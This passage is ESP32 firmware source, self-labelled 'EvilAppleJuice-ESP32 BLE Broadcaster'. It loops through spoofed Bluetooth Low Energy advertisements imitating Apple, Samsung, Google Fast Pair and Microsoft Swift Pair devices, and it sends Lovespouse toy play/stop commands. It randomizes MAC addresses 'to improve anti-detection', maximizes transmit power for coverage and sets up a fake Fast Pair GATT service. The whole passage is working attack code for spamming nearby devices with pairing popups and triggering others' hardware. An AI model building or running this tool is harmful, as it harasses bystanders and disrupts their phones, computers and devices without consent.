  // ========== Group 4: Other Devices (3 subcategories) ==========
  LOG(">>> Loading Other devices...");

  // ========== Group 4: Other Devices ==========
/*
// Custom (custom devices - migrated to ALL_DEVICES)
s_categoryStartIdx[DEVICE_OTHER_CUSTOM] = idx;
for (int i = 0; i < NUM_CUSTOM_DEVICES && idx < MAX_DEVICES; i++, idx++) {
  s_deviceList[idx].name     = CUSTOM_DEVICES[i].name;
  s_deviceList[idx].filler   = fillCustomPacket;
  s_deviceList[idx].data     = &CUSTOM_DEVICES[i];
  s_deviceList[idx].pduType  = 1;
  s_deviceList[idx].category = DEVICE_OTHER_CUSTOM;
}
s_categoryCounts[DEVICE_OTHER_CUSTOM] = idx - s_categoryStartIdx[DEVICE_OTHER_CUSTOM];
LOG("    [Other-Custom] Loaded %d devices", s_categoryCounts[DEVICE_OTHER_CUSTOM]);
*/

  // Lovespouse Play (playback command)
  s_categoryStartIdx[DEVICE_OTHER_LOVESPOUSE_PLAY] = idx;
  for (int i = 0; i < NUM_LOVESPOUSE_PLAY_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = LOVESPOUSE_PLAY_DEVICES[i].name;
    s_deviceList[idx].filler   = fillLovespousePacket;
    s_deviceList[idx].data     = &LOVESPOUSE_PLAY_DEVICES[i];
    s_deviceList[idx].pduType  = 0;  // Non-connectable advertising
    s_deviceList[idx].category = DEVICE_OTHER_LOVESPOUSE_PLAY;
  }
  s_categoryCounts[DEVICE_OTHER_LOVESPOUSE_PLAY] = idx - s_categoryStartIdx[DEVICE_OTHER_LOVESPOUSE_PLAY];
  LOG("    [Other-LovespousePlay] Loaded %d devices", s_categoryCounts[DEVICE_OTHER_LOVESPOUSE_PLAY]);

  // Lovespouse Stop (stop command)
  s_categoryStartIdx[DEVICE_OTHER_LOVESPOUSE_STOP] = idx;
  for (int i = 0; i < NUM_LOVESPOUSE_STOP_DEVICES && idx < MAX_DEVICES; i++, idx++) {
    s_deviceList[idx].name     = LOVESPOUSE_STOP_DEVICES[i].name;
    s_deviceList[idx].filler   = fillLovespousePacket;
    s_deviceList[idx].data     = &LOVESPOUSE_STOP_DEVICES[i];
    s_deviceList[idx].pduType  = 0;  // Non-connectable advertising
    s_deviceList[idx].category = DEVICE_OTHER_LOVESPOUSE_STOP;
  }
  s_categoryCounts[DEVICE_OTHER_LOVESPOUSE_STOP] = idx - s_categoryStartIdx[DEVICE_OTHER_LOVESPOUSE_STOP];
  LOG("    [Other-LovespouseStop] Loaded %d devices", s_categoryCounts[DEVICE_OTHER_LOVESPOUSE_STOP]);

  // Count total Other devices
  int otherTotal = 0;
  for (int c = CATEGORY_OTHER_START; c <= CATEGORY_OTHER_END; c++) otherTotal += s_categoryCounts[c];
  LOG(">>> Total Other devices: %d", otherTotal);

  // Update total device count
  s_totalDevices = idx;

  // Initialize group info (calculate total devices per group)
  for (int i = 0; i < NUM_GROUPS; i++) {
    s_categoryGroups[i].totalCount = 0;
    for (int c = s_categoryGroups[i].startCategory; c <= s_categoryGroups[i].endCategory; c++) {
      s_categoryGroups[i].totalCount += s_categoryCounts[c];
    }
    s_categoryGroups[i].currentIdx = 0;  // Reset current polling offset
  }

  // ==================== Precomputed Device Mapping Table (O(1) Lookup) ====================
  // Precompute device indices for each group and store in the mapping table
  // Allows performBroadcast to get the index in s_deviceList directly via groupIdx and offset
  for (int groupIdx = 0; groupIdx < NUM_GROUPS; groupIdx++) {
    CategoryGroup& group = s_categoryGroups[groupIdx];
    int mapOffset = 0;  // Offset of the current group in the mapping table
    for (int c = group.startCategory; c <= group.endCategory; c++) {
      int catCount = s_categoryCounts[c];
      int catStart = s_categoryStartIdx[c];
      for (int i = 0; i < catCount && mapOffset < MAX_DEVICES; i++) {
        s_groupDeviceMap[groupIdx][mapOffset++] = catStart + i;
      }
    }
  }

  // Print device loading completion log
  LOG("========================================");
  LOG("Device loading complete! Total: %d devices", s_totalDevices);
  LOG("  - Apple Devices: %d", s_categoryGroups[0].totalCount);
  LOG("  - Android Devices: %d", s_categoryGroups[1].totalCount);
  LOG("  - PC Devices: %d", s_categoryGroups[2].totalCount);
  LOG("  - Other Devices: %d", s_categoryGroups[3].totalCount);
  LOG("========================================");
}

// ==================== Set Maximum TX Power ====================
// Sets all BLE power types to maximum to ensure maximum broadcast coverage
// Includes: default power, advertising power, scan power, connection handle power
static void setMaxTxPower() {
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, MAX_TX_POWER_LVL);  // Default power
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV,     MAX_TX_POWER_LVL);  // Advertising power
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_SCAN,    MAX_TX_POWER_LVL);  // Scan power
  // Set power for all connection handles (9 total)
  for (int i = ESP_BLE_PWR_TYPE_CONN_HDL0; i <= ESP_BLE_PWR_TYPE_CONN_HDL8; i++) {
    esp_ble_tx_power_set(static_cast<esp_ble_power_type_t>(i), MAX_TX_POWER_LVL);
  }
}

// ==================== LED Status Control (Device Category Indicator) ====================
// Controls LED state based on the currently broadcast device category for visual identification
// Apple devices: Right LED on
// Android devices: Left LED on
// PC devices: Left LED on
// Other devices: Both LEDs on
static void setLedState(DeviceCategory category) {
#if LED_ENABLE == 1
  if (category >= CATEGORY_APPLE_START && category <= CATEGORY_APPLE_END) {
    LED_OFF(LEFT_LED_GPIO);
    LED_ON(RIGHT_LED_GPIO);
  }
  else if (category >= CATEGORY_ANDROID_START && category <= CATEGORY_ANDROID_END) {
    LED_ON(LEFT_LED_GPIO);
    LED_OFF(RIGHT_LED_GPIO);
  }
  else if (category == DEVICE_PC_MICROSOFT_SWIFT_PAIR) {
    LED_ON(LEFT_LED_GPIO);
    LED_OFF(RIGHT_LED_GPIO);
  }
  else {
    LED_ON(LEFT_LED_GPIO);
    LED_ON(RIGHT_LED_GPIO);
  }
#endif
}

// ==================== Round Complete LED Blink Indicator ====================
// After a broadcast round finishes, LEDs blink alternately twice to indicate round end
static void flashRoundComplete() {
#if LED_ENABLE == 1
  for (int i = 0; i < 2; i++) {
    LED_ON(LEFT_LED_GPIO);
    LED_OFF(RIGHT_LED_GPIO);
    esp_rom_delay_us(30000);   // On for 30ms (using esp_rom_delay_us to avoid blocking scheduler)
    LED_OFF(LEFT_LED_GPIO);
    LED_ON(RIGHT_LED_GPIO);
    esp_rom_delay_us(30000);   // On for 30ms
  }
  LED_OFF(LEFT_LED_GPIO);
  LED_OFF(RIGHT_LED_GPIO);
#endif
}

// ==================== BLE Initialization (with Retry Mechanism) ====================
// Under RF interference, esp_bt_controller_init() may return ESP_ERR_BT_NO_MEM
// Therefore a retry mechanism is implemented, up to BLE_INIT_RETRY_MAX attempts
// 100ms per retry (50ms disable + 50ms enable)
static bool initBLE() {
  int retry = 0;
  while (retry < BLE_INIT_RETRY_MAX) {
    // Disable then enable BLE controller to ensure a clean state
    esp_bt_controller_disable();
    delay(50);
    esp_bt_controller_enable(ESP_BT_MODE_BLE);
    delay(50);

    // Initialize BLE device (empty name, dynamically set later)
    BLEDevice::init("");
    esp_ble_gap_set_device_name("");

    // Create BLE Server (even though we only advertise, Server object is needed to get Advertising)
  s_pServer = BLEDevice::createServer();
if (!s_pServer) { retry++; continue; }
s_advertising = s_pServer->getAdvertising();// Get advertising controller

    // Get advertising controller
    //s_advertising = pServer->getAdvertising();
    if (!s_advertising) { retry++; continue; }

    // Set advertising interval (0x00A4 = 128.75ms, avoids iOS Coalescing)
    s_advertising->setMinInterval(ADV_MIN_INTERVAL);
    s_advertising->setMaxInterval(ADV_MAX_INTERVAL);

    // Set initial random MAC address
    esp_bd_addr_t init_addr;
    generateRandomMac(init_addr);
    s_advertising->setDeviceAddress(init_addr, BLE_ADDR_TYPE_RANDOM);

    // Set max TX power
    setMaxTxPower();
    LOG("BLE initialized (attempt %d)", retry + 1);
    return true;
  }

  // All retries failed, log error
  LOG("FATAL: BLE init failed after %d retries", BLE_INIT_RETRY_MAX);
  return false;
}

#define ROUND_DELAY_MS 3000  // Rest time after each broadcast round (3 seconds)

// ==================== Find Next Device Index in Group (O(1) Lookup) ====================
// Directly retrieves device index from precomputed mapping table s_groupDeviceMap
// O(1) time complexity, eliminating runtime loop search
// Return value: device index in s_deviceList, or -1 if this group is exhausted
static inline int findNextDeviceInGroup(int groupIdx, int currentGroupIndex) {
  CategoryGroup& group = s_categoryGroups[groupIdx];
  if (currentGroupIndex >= group.totalCount) {
    return -1;  // This group has finished iterating
  }
  return s_groupDeviceMap[groupIdx][currentGroupIndex];  // Direct table lookup
}

// ==================== Execute Single Broadcast (Core Polling Logic) ====================
// Broadcasts one device per call
// Uses round-robin rotation for true interleaved polling (Apple -> Android -> PC -> Other -> Apple -> Android...)
// When one group has more devices than others, extra rotations distribute them evenly
static esp_bd_addr_t s_adv_addr;
static bool s_addr_initialized = false;
// ==================== Execute Single Broadcast (Core Polling Logic) ====================

static void performBroadcast() {
    if (!s_isInitialized || !s_advertising || s_totalDevices <= 0) return;

    bool isNewRound = (s_devicesBroadcastThisRound == 0);
    if (isNewRound) {
        s_roundCount++;
        for (int i = 0; i < NUM_GROUPS; i++) {
            s_groupCurrentIdx[i] = 0;
        }
        s_globalRoundIdx = 0;
        LOG("========== Starting Round %d ==========", s_roundCount);
        LOG("Broadcasting %d devices this round, estimated time: %.1f s",
            s_totalDevices,
            s_totalDevices * 0.3f + 3.0f);   // Direct seconds
    }

    int targetGroupIdx = -1;
    int targetDeviceIdx = -1;
    int searchAttempts = 0;
    while (searchAttempts < NUM_GROUPS * 2) {
        int groupIdx = s_globalRoundIdx % NUM_GROUPS;
        s_globalRoundIdx++;
        if (s_groupCurrentIdx[groupIdx] < s_categoryGroups[groupIdx].totalCount) {
            targetGroupIdx = groupIdx;
            targetDeviceIdx = findNextDeviceInGroup(groupIdx, s_groupCurrentIdx[groupIdx]);
            break;
        }
        searchAttempts++;
    }

    if (targetGroupIdx < 0 || targetDeviceIdx < 0) return;

    const DeviceDesc& desc = s_deviceList[targetDeviceIdx];

    // ========== Category Flags ==========
    bool isApple = (desc.category >= CATEGORY_APPLE_START && desc.category <= CATEGORY_APPLE_END);
    bool isSamsung = (desc.category == DEVICE_ANDROID_SAMSUNG_BUDS || desc.category == DEVICE_ANDROID_SAMSUNG_WATCH);
    bool isFastPair = (desc.category >= DEVICE_ANDROID_FAST_PAIR && desc.category <= DEVICE_ANDROID_FAST_PAIR_PHONE);
    bool isLovespouse = (desc.category == DEVICE_OTHER_LOVESPOUSE_PLAY || desc.category == DEVICE_OTHER_LOVESPOUSE_STOP);

    LOG_DEVICE(s_categoryNames[desc.category], desc.name, s_devicesBroadcastThisRound + 1, s_totalDevices);

    // ========== Configure Advertising Parameters ==========
    generateRandomMac(s_adv_addr);
    s_advertising->setDeviceAddress(s_adv_addr, BLE_ADDR_TYPE_RANDOM);

    updateRandomDeviceName();

    BLEAdvertisementData ad;
    desc.filler(ad, desc.data);

    // Samsung Buds scan response
    if (desc.category == DEVICE_ANDROID_SAMSUNG_BUDS) {
        BLEAdvertisementData scanRsp;
        uint8_t scanData[] = {
            0x10, 0xFF, 0x75, 0x00,
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
            0x00, 0x00, 0x00, 0x00
        };
        scanRsp.addData(std::string(reinterpret_cast<char*>(scanData), sizeof(scanData)));
        s_advertising->setScanResponseData(scanRsp);
    }

    // Add Service UUID for Fast Pair
    if (isFastPair) {
        uint8_t serviceUUID_AD[] = {0x03, 0x03, 0x2C, 0xFE};
        ad.addData(std::string(reinterpret_cast<const char*>(serviceUUID_AD), sizeof(serviceUUID_AD)));
    }

    setOptimalPduType(s_advertising, desc.pduType);
    s_advertising->setAdvertisementData(ad);

    // ========== Broadcast Execution Strategy (Each branch manages start/stop independently) ==========
    if (isLovespouse) {
        // High-frequency burst: 10x 30ms, 5ms gap, ~350ms total
        for (int i = 0; i < 10; i++) {
            s_advertising->start();
            esp_rom_delay_us(30000);
            s_advertising->stop();
            esp_rom_delay_us(5000);
        }
        vTaskDelay(pdMS_TO_TICKS(50));
    }
    else if (isFastPair) {
        // Hold 300~500ms, enough for Android to connect
        uint32_t duration = 300 + (fastRandom() % 200);
        s_advertising->start();
        vTaskDelay(pdMS_TO_TICKS(duration));
        s_advertising->stop();
    }
    else if (isApple || isSamsung) {
        // Short burst 3x, 280ms total
        for (int i = 0; i < 3; i++) {
            s_advertising->start();
            esp_rom_delay_us(80000);
            s_advertising->stop();
            esp_rom_delay_us(20000);
        }
    }
    else {
        // Other devices (Swift Pair, etc.) single broadcast 100ms
        s_advertising->start();
        vTaskDelay(pdMS_TO_TICKS(100));
        s_advertising->stop();
    }

    // ========== LED Indication (Disabled) ==========
    setLedState(desc.category);
    LED_OFF(LEFT_LED_GPIO);
    LED_OFF(RIGHT_LED_GPIO);

    // ========== Random Inter-Device Gap (10~30ms, anti-collision) ==========
    uint32_t gapMs = 10 + (fastRandom() % 20);
    vTaskDelay(pdMS_TO_TICKS(gapMs));

    // ========== Update Indices ==========
    s_groupCurrentIdx[targetGroupIdx]++;
    s_devicesBroadcastThisRound++;

    // ========== Check Round Completion ==========
    bool allDone = true;
    for (int i = 0; i < NUM_GROUPS; i++) {
        if (s_groupCurrentIdx[i] < s_categoryGroups[i].totalCount) {
            allDone = false;
            break;
        }
    }

    if (allDone) {
        flashRoundComplete();
        LOG("========== Round %d Complete ==========", s_roundCount);
        LOG("Round Statistics:");
        LOG("  - Apple Devices: %d", s_categoryGroups[0].totalCount);
        LOG("  - Android Devices: %d", s_categoryGroups[1].totalCount);
        LOG("  - PC Devices: %d", s_categoryGroups[2].totalCount);
        LOG("  - Other Devices: %d", s_categoryGroups[3].totalCount);
        LOG("Resting %d seconds before next round...", ROUND_DELAY_MS / 1000);
        s_devicesBroadcastThisRound = 0;
        vTaskDelay(pdMS_TO_TICKS(ROUND_DELAY_MS));
    }
}

// ==================== setup Initialization (Arduino Entry Point) ====================
// Runs once at boot to initialize Serial, LEDs, BLE, and the device list
void setup() {
  // Initialize serial logging (if enabled)
#if ENABLE_LOG == 1
  Serial.begin(115200);
  delay(100);  // Wait for serial ready
  LOG("========================================");
  LOG("  EvilAppleJuice-ESP32 BLE Broadcaster");
  LOG("  Version: Full Protocol Support");
  LOG("  Logging: Enabled");
  LOG("========================================");
#endif

  // Initialize LED pins (set to output mode, off by default)
  gpio_set_direction(LEFT_LED_GPIO,  GPIO_MODE_OUTPUT);
  gpio_set_direction(RIGHT_LED_GPIO, GPIO_MODE_OUTPUT);
  LED_OFF(LEFT_LED_GPIO);
  LED_OFF(RIGHT_LED_GPIO);

  // LED self-test (blink once to indicate startup)
#if LED_ENABLE == 1
  LED_ON(LEFT_LED_GPIO);
  LED_ON(RIGHT_LED_GPIO);
  delay(200);
  LED_OFF(LEFT_LED_GPIO);
  LED_OFF(RIGHT_LED_GPIO);
#endif

  // Initialize PRNG seed (using hardware RNG to improve anti-detection)
  s_rngState = esp_random();

  // Initialize BLE controller (with retry mechanism)
  LOG("Initializing BLE...");
  if (!initBLE()) {
    // BLE initialization failed, enter error state (LEDs blink alternately)
    LOG("BLE initialization failed!");
    while (1) {
      LED_ON(LEFT_LED_GPIO);
      delay(100);
      LED_OFF(LEFT_LED_GPIO);
      LED_ON(RIGHT_LED_GPIO);
      delay(100);
      LED_OFF(RIGHT_LED_GPIO);
    }
  }

  // BLE initialized successfully, load device list
  LOG("BLE initialized successfully!");
  LOG("Loading device list...");

  initDeviceList();
  s_isInitialized = true;  // Mark system initialization complete
 
// Must be called after BLEDevice initialization
  // ========== Fast Pair Standard GATT Service (Full 128-bit Characteristics) ==========
  if (s_pServer) {
      // 1. Create Fast Pair primary service (using standard UUID)
      BLEService* pFpService = s_pServer->createService(BLEUUID("FE2C1233-8366-4814-8EB0-01DE32100BEA"));
      if (pFpService) {
          // Characteristic 1: Model ID (Read-only)
          BLECharacteristic* pModelChar = pFpService->createCharacteristic(
              BLEUUID("FE2C1233-8366-4814-8EB0-01DE32100BEA"),
              BLECharacteristic::PROPERTY_READ
          );
          uint8_t modelId[3] = {0x8A, 0x8F, 0x23};  // Example: WF-1000XM5, can be dynamic later
          pModelChar->setValue(modelId, 3);
          
          // Characteristic 2: Key-based Pairing (Write + Indicate) -- Core
          BLECharacteristic* pKeyChar = pFpService->createCharacteristic(
              BLEUUID("FE2C1234-8366-4814-8EB0-01DE32100BEA"),
              BLECharacteristic::PROPERTY_WRITE | BLECharacteristic::PROPERTY_INDICATE
          );
          // Even without a write callback, the characteristic just needs to exist

          // Characteristic 3: Passkey (Write)
          BLECharacteristic* pPasskeyChar = pFpService->createCharacteristic(
              BLEUUID("FE2C1235-8366-4814-8EB0-01DE32100BEA"),
              BLECharacteristic::PROPERTY_WRITE
          );

          // Characteristic 4: Account Key (Write)
          BLECharacteristic* pAccountKeyChar = pFpService->createCharacteristic(
              BLEUUID("FE2C1236-8366-4814-8EB0-01DE32100BEA"),
              BLECharacteristic::PROPERTY_WRITE
          );

          pFpService->start();
          LOG("Fast Pair standard GATT service created");
      } else {
          LOG("WARNING: Failed to create Fast Pair standard service");
      }
  } else {
      LOG("ERROR: s_pServer is null");
      while (1) delay(1000);
  }
  // ============================================================
// Note: Never call pServer->getAdvertising()->start() here,
// because performBroadcast() in the main loop manages starting and stopping advertising.
// =====================================================

  // Print initialization complete log and broadcast parameters
  LOG("System initialization complete, starting broadcast...");
  LOG("Broadcast parameters:");
  LOG("  - Broadcast delay: %d-%d ms", BROADCAST_DELAY_MIN_MS, BROADCAST_DELAY_MAX_MS);
  LOG("  - Round interval: %d s", ROUND_DELAY_MS / 1000);
  LOG("  - TX power: Max");
  LOG("========================================");
}

// ==================== loop Main Loop (Arduino Main Loop) ====================
// After initialization, continuously calls this function to broadcast
// Broadcasts one device per call in a loop
void loop() {
  performBroadcast();
}
